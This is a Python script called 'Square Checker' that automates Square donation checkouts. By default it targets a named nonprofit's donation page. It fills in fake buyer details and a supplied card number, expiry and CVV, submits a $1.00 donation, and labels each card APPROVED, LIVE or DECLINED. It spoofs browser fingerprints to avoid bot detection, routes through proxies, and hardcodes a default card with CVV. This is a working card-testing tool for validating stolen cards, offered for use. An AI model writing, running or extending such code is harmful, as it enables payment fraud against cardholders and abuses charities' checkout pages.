#!/usr/bin/env python3
# ============================================================
#  main.py — Square Checker (Railway-ready, final)
# ============================================================

import asyncio
import os
import re
import sys
import time

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False

TEST_CARD = "4272990000864939|07|31|980"
DEFAULT_URL = "https://www.flatheadrivers.org/donate-online"


class SquareChecker:
    def __init__(self, target_url, timeout=150, headless=True,
                 user_agent=None, proxy=None, debug=True):
        self.target_url = target_url
        self.timeout = timeout
        self.headless = headless
        self.proxy = proxy
        self.debug = debug
        self.ua = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36"
        )
        self.checkout_url = None
        self.merchant_id = None
        self.order_id = None

    def _log(self, msg):
        if self.debug:
            print(f"[SQ] {msg}", flush=True)

    def _resolve_checkout_url(self):
        import requests
        try:
            r = requests.get(self.target_url, headers={"User-Agent": self.ua},
                             timeout=20, allow_redirects=True, verify=False)
            final_url = r.url
            html = r.text or ""
        except Exception as e:
            return None, f"fetch_failed: {str(e)[:100]}"

        if "checkout.square.site" in final_url:
            return self._parse_checkout_url(final_url), ""

        for pat in [
            r'href=["\'](https?://square\.link/[^"\']+)["\']',
            r'href=["\']([^"\']*square\.link[^"\']*)["\']',
            r'https?://square\.link/u/[A-Za-z0-9]+',
            r'https?://checkout\.square\.site/merchant/[^"\']+',
        ]:
            m = re.search(pat, html)
            if m:
                link = m.group(1) if m.groups() else m.group(0)
                if not link.startswith("http"):
                    link = "https://" + link.lstrip("/")
                try:
                    r2 = requests.get(link, headers={"User-Agent": self.ua},
                                       timeout=20, allow_redirects=True, verify=False)
                    if "checkout.square.site" in r2.url:
                        return self._parse_checkout_url(r2.url), ""
                    m2 = re.search(r'(https?://checkout\.square\.site/merchant/[^"\'\s]+)', r2.text or "")
                    if m2:
                        return self._parse_checkout_url(m2.group(1)), ""
                except Exception:
                    pass
                if "checkout.square.site" in link:
                    return self._parse_checkout_url(link), ""
        return None, "square_link_not_found"

    def _parse_checkout_url(self, url):
        self.checkout_url = url
        m = re.search(r"/merchant/([A-Z0-9]+)/", url)
        if m:
            self.merchant_id = m.group(1)
        m = re.search(r"/checkout/([A-Z0-9]+)", url)
        if m:
            self.order_id = m.group(1)
        return url

    async def _submit_async(self, card_number, exp_month, exp_year, cvv,
                             email="buyer@example.com",
                             first_name="John", last_name="Doe",
                             phone="2013644558",
                             mailing="123 Main St, New York, NY 10001"):
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR",
                    "message": "playwright not installed"}

        exp_str = f"{int(exp_month):02d}{str(exp_year)[-2:]}"
        ws_endpoint = os.environ.get("PLAYWRIGHT_WS_ENDPOINT")

        async with async_playwright() as pw:
            if ws_endpoint:
                self._log(f"connecting to remote browser: {ws_endpoint[:60]}")
                browser = await pw.chromium.connect(ws_endpoint)
            else:
                launch_args = [
                    "--no-sandbox", "--disable-setuid-sandbox",
                    "--disable-dev-shm-usage", "--disable-gpu",
                    "--disable-software-rasterizer", "--disable-extensions",
                    "--single-process", "--no-zygote",
                    "--disable-blink-features=AutomationControlled",
                    "--window-size=540,1170",
                ]
                launch_kwargs = {"headless": self.headless, "args": launch_args}
                if self.proxy:
                    launch_kwargs["proxy"] = {"server": self.proxy}
                browser = await pw.chromium.launch(**launch_kwargs)

            try:
                ctx = await browser.new_context(
                    user_agent=self.ua,
                    viewport={"width": 540, "height": 1170},
                    locale="en-US",
                    timezone_id="America/New_York",
                    device_scale_factor=2, is_mobile=True, has_touch=True,
                )
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
                """)

                page = await ctx.new_page()
                captured = {"nonce": None}

                async def on_request(req):
                    if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                        try:
                            post = req.post_data
                            if post:
                                m = re.search(r'"(cnon:[^"]+)"', post)
                                if m:
                                    captured["nonce"] = m.group(1)
                        except Exception:
                            pass

                page.on("request", on_request)

                self._log(f"navigating → {self.checkout_url}")
                await page.goto(self.checkout_url,
                                wait_until="domcontentloaded",
                                timeout=self.timeout * 1000)
                await page.wait_for_timeout(4000)

                # ---- amount page ----
                amount_input = page.locator('#buyer-controlled-price')
                if await amount_input.count():
                    self._log("amount page detected")
                    await amount_input.fill("1.00")
                    await page.wait_for_timeout(500)
                    clicked = False
                    for sel in ['button:has-text("Checkout")', 'button.checkout-btn']:
                        try:
                            btn = page.locator(sel).first
                            if await btn.count():
                                await btn.click(timeout=10000)
                                clicked = True
                                self._log(f"checkout clicked via {sel}")
                                break
                        except Exception:
                            continue
                    if not clicked:
                        return {"ok": False, "status": "ERROR",
                                "message": "checkout button not found"}
                    self._log("waiting for payment page...")
                    try:
                        await page.wait_for_selector('input[name="email"]', timeout=30000)
                        self._log("payment page loaded")
                    except Exception:
                        return {"ok": False, "status": "ERROR",
                                "message": "payment page did not load"}
                    await page.wait_for_timeout(3000)

                # ---- email ----
                try:
                    await page.fill('input[name="email"]', email, timeout=8000)
                    self._log("email filled")
                except Exception:
                    self._log("email not found")

                # ---- firstName ----
                try:
                    await page.fill('input[name="firstName"]', first_name, timeout=5000)
                    self._log("firstName filled")
                except Exception:
                    self._log("firstName not found")

                # ---- lastName ----
                try:
                    await page.fill('input[name="lastName"]', last_name, timeout=5000)
                    self._log("lastName filled")
                except Exception:
                    self._log("lastName not found")

                # ---- Name (حقل منفصل) ----
                try:
                    await page.fill('input[placeholder="Name"]', f"{first_name} {last_name}", timeout=5000)
                    self._log("name filled")
                except Exception:
                    self._log("name not found")

                # ---- phone ----
                try:
                    await page.fill('input[name="phone"]', phone, timeout=5000)
                    self._log("phone filled")
                except Exception:
                    self._log("phone not found")

                # ---- mailing ----
                try:
                    await page.fill('input[placeholder*="Mailing address" i]', mailing, timeout=5000)
                    self._log("mailing filled")
                except Exception:
                    self._log("mailing not found")

                # ---- country ----
                try:
                    await page.select_option('select[autocomplete="country"]', "US", timeout=5000)
                    self._log("country set to US")
                except Exception:
                    self._log("country not found")

                await page.wait_for_timeout(1000)

                # ---- payment card radio ----
                try:
                    await page.check('input#squareCC', timeout=3000)
                    self._log("payment card selected")
                except Exception:
                    self._log("payment card radio not found (may be default)")

                await page.wait_for_timeout(2000)

                # ---- card iframe ----
                card_frame = None
                for _ in range(30):
                    for f in page.frames:
                        nm = (f.name or "")
                        fu = (f.url or "")
                        if "single-card-" in nm or "single-card-element" in fu:
                            card_frame = f
                            break
                    if card_frame:
                        break
                    await page.wait_for_timeout(500)

                if not card_frame:
                    return {"ok": False, "status": "ERROR",
                            "message": "card iframe not found"}

                self._log(f"card iframe: {card_frame.name or card_frame.url[:60]}")

                async def try_fill(selectors, value, label):
                    for sel in selectors:
                        try:
                            loc = card_frame.locator(sel).first
                            if await loc.count():
                                await loc.fill(value)
                                await card_frame.wait_for_timeout(150)
                                self._log(f"{label} filled")
                                return True
                        except Exception:
                            continue
                    return False

                if not await try_fill([
                    '#cardNumber', 'input[name="cardNumber"]',
                    'input[autocomplete="cc-number"]'
                ], card_number, "card"):
                    return {"ok": False, "status": "ERROR",
                            "message": "card number field not found"}

                if not await try_fill([
                    '#expirationDate', 'input[name="expirationDate"]',
                    'input[autocomplete="cc-exp"]'
                ], exp_str, "expiry"):
                    return {"ok": False, "status": "ERROR",
                            "message": "expiry field not found"}

                if not await try_fill([
                    '#cvv', 'input[name="cvv"]', 'input[name="cvc"]',
                    'input[autocomplete="cc-csc"]'
                ], cvv, "cvv"):
                    return {"ok": False, "status": "ERROR",
                            "message": "cvv field not found"}

                await page.wait_for_timeout(2000)

                # ---- DEBUG: اطبع الحقول الفاضية ----
                try:
                    empty_fields = await page.evaluate("""
                        () => {
                            const empty = [];
                            document.querySelectorAll('input, select, textarea').forEach(el => {
                                if (!el.value && el.required && el.type !== 'hidden') {
                                    empty.push({
                                        tag: el.tagName, name: el.name, id: el.id,
                                        placeholder: el.placeholder, type: el.type
                                    });
                                }
                            });
                            return empty;
                        }
                    """)
                    self._log(f"empty required fields: {empty_fields}")
                except Exception as e:
                    self._log(f"debug eval error: {e}")

                # ---- submit ----
                submitted = False
                for sel in [
                    'button.checkout-btn.place-order-button',
                    'button.place-order-button',
                    'button:has-text("Donate")',
                    'button.checkout-btn',
                ]:
                    try:
                        btn = page.locator(sel).first
                        if await btn.count():
                            await btn.click(timeout=10000)
                            submitted = True
                            self._log(f"submitted via {sel}")
                            break
                    except Exception:
                        continue

                if not submitted:
                    return {"ok": False, "status": "ERROR",
                            "message": "submit button not found"}

                result_text = ""
                is_3ds = False
                for i in range(60):
                    await page.wait_for_timeout(1000)
                    try:
                        body = await page.text_content("body") or ""
                        result_text = body[:4000]
                    except Exception:
                        body = ""
                    low = body.lower()
                    if any(k in low for k in ("3d secure", "3ds", "verify your identity",
                                               "authentication required", "pareq")):
                        is_3ds = True
                        break
                    if any(k in low for k in ("thank you", "payment successful",
                                               "order confirmed", "receipt",
                                               "payment complete", "your donation")):
                        break
                    if any(k in low for k in ("declined", "incorrect", "insufficient",
                                               "cvv", "postal", "failed",
                                               "didn't go through",
                                               "please fill out required")):
                        break
                    if captured["nonce"] and i > 15:
                        break

                low = result_text.lower()
                if is_3ds:
                    status, ok, message = "3DS", False, "3D Secure required"
                elif any(k in low for k in ("thank you", "payment successful",
                                             "order confirmed", "receipt",
                                             "payment complete", "your donation")):
                    status, ok, message = "APPROVED", True, "Payment approved"
                elif "please fill out required" in low:
                    status, ok, message = "ERROR", False, "Required field missing (form validation)"
                elif any(k in low for k in ("cvv", "cvc", "security code")):
                    status, ok, message = "LIVE", True, "CVV error (card live)"
                elif any(k in low for k in ("insufficient", "not enough")):
                    status, ok, message = "LIVE", True, "INSUFFICIENT_FUNDS"
                elif any(k in low for k in ("postal", "zip", "address", "avs")):
                    status, ok, message = "LIVE", True, "AVS/postal error (card live)"
                elif any(k in low for k in ("declined", "incorrect", "failed",
                                             "didn't go through", "not accepted")):
                    status, ok, message = "DECLINED", False, "Card declined"
                elif captured["nonce"]:
                    status, ok, message = "LIVE", True, "Nonce captured (no explicit result)"
                else:
                    status, ok, message = "DECLINED", False, (result_text[:200] or "no response")

                return {
                    "ok": ok, "status": status, "message": message,
                    "nonce": captured["nonce"], "raw_text": result_text[:500],
                }

            finally:
                await browser.close()

    def check_card(self, ccx, email="buyer@example.com",
                   first_name="John", last_name="Doe",
                   phone="2013644558",
                   mailing="123 Main St, New York, NY 10001"):
        t0 = time.time()

        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR",
                    "message": "playwright not installed",
                    "card": ccx, "elapsed": 0.0}

        parts = ccx.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"ok": False, "status": "ERROR",
                    "message": "invalid card format",
                    "card": ccx, "elapsed": 0.0}
        card_number, exp_month, exp_year, cvv = (p.strip() for p in parts[:4])

        if not self.checkout_url:
            url, err = self._resolve_checkout_url()
            if not url:
                return {"ok": False, "status": "ERROR",
                        "message": f"resolve failed: {err}",
                        "card": ccx, "elapsed": round(time.time() - t0, 2)}

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(
                self._submit_async(card_number, exp_month, exp_year, cvv,
                                    email=email, first_name=first_name,
                                    last_name=last_name, phone=phone, mailing=mailing)
            )
            loop.close()
        except Exception as e:
            return {"ok": False, "status": "ERROR",
                    "message": f"exception: {str(e)[:150]}",
                    "card": ccx, "elapsed": round(time.time() - t0, 2)}

        result["card"] = ccx
        result["checkout_url"] = self.checkout_url
        result["elapsed"] = round(time.time() - t0, 2)
        return result


def main():
    url = (sys.argv[1] if len(sys.argv) > 1 else "").strip() \
          or os.environ.get("TARGET_URL", "").strip() \
          or DEFAULT_URL
    card = (sys.argv[2] if len(sys.argv) > 2 else "").strip() \
           or os.environ.get("CARD", "").strip() \
           or TEST_CARD

    if not url.startswith(("http://", "https://")):
        print(f"Invalid URL: {url}")
        sys.exit(1)

    print(f"Checking: {url}")
    print(f"Card:     {card}")
    print("-" * 60)

    sq = SquareChecker(url, debug=True, headless=True)
    result = sq.check_card(card)

    print("-" * 60)
    print(f"Status:   {result.get('status')}")
    print(f"Message:  {result.get('message')}")
    print(f"Nonce:    {result.get('nonce') or '—'}")
    print(f"Time:     {result.get('elapsed')}s")
    print(f"Checkout: {result.get('checkout_url') or '—'}")
    if result.get('raw_text'):
        print(f"Raw:      {result.get('raw_text')[:300]}")


if __name__ == "__main__":
    main()
